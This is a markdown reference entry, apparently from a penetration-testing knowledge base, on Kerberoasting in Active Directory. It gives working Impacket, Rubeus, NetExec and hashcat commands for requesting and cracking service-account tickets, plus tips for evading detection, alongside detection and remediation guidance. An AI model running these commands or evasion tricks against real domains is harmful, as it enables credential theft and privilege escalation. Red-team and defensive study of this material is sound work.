---
id: AD-KERBEROASTING
title: "Kerberoasting"
category: active-directory
attack: ["T1558.003"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "spn", "kerberoast", "hashcat"]
tools: ["impacket", "rubeus", "hashcat", "netexec"]
risk: medium
---
# Kerberoasting

> **ATT&CK:** T1558.003 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** medium

## Overview

Any authenticated domain user can request a Kerberos service ticket (TGS) for any account that has a Service Principal Name (SPN). Part of that ticket is encrypted with the service account's password-derived key, so the ticket can be cracked offline to recover the plaintext password. It is a staple privilege-escalation move because service accounts are often over-privileged and have weak, rarely rotated passwords. RC4 (etype 0x17) tickets crack far faster than AES, so attackers frequently downgrade.

## Commands

```bash
# Impacket: enumerate SPN accounts and request all crackable TGS hashes.
GetUserSPNs.py <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request -outputfile hashes.kerberoast
# Roast a single targeted service account instead of everything (quieter).
GetUserSPNs.py <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request-user <TARGET_USER>
# Windows in-memory roast of all SPN accounts; /nowrap gives clean hashcat lines.
Rubeus.exe kerberoast /outfile:hashes.kerberoast /nowrap
# Roast only accounts that still allow RC4 while avoiding touching AES-only ones (reduced noise).
Rubeus.exe kerberoast /user:<TARGET_USER> /rc4opsec /tgtdeleg
# Trigger Kerberoasting through NetExec.
netexec ldap <DC_IP> -u <USER> -p '<PASSWORD>' --kerberoasting kerb.out
# Offline crack of $krb5tgs$23$ (RC4) hashes; use -m 19700 for AES-256 (etype 18).
hashcat -m 13100 -a 0 hashes.kerberoast <WORDLIST> -r rules/best64.rule
```

## Detection & OPSEC

Every roast produces a DC Kerberos service-ticket event 4769 (TGS-REQ). The high-signal indicators are Ticket Encryption Type 0x17 (RC4) in the 4769 record, plus an unusual spike of 4769 events for many distinct service names from one source account/host in a short window. A single user requesting tickets for dozens of SPNs, especially with RC4 when the domain otherwise uses AES, is a classic detection. Targeting one SPN at a time and requesting only accounts that already permit RC4 reduces the anomaly. Cracking itself is entirely offline and invisible to the domain.

## Remediation

Use group Managed Service Accounts (gMSA/dMSA) or machine accounts with 120-character auto-rotated passwords for services; for human-managed service accounts enforce long (25+ char) random passphrases and regular rotation. Disable RC4 for Kerberos (set msDS-SupportedEncryptionTypes to AES-only / configure via GPO 'Network security: Configure encryption types allowed for Kerberos') so tickets are AES-encrypted and far harder to crack. Remove unnecessary SPNs and never make service accounts members of privileged groups. Alert on 4769 with encryption type 0x17 and on a single principal requesting tickets for an abnormal number of SPNs; deploy a Kerberoast honeypot account (fake SPN, long password, Defender for Identity flag).

## References

- https://attack.mitre.org/techniques/T1558/003/
- https://www.thehacker.recipes/ad/movement/kerberos/kerberoast
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast

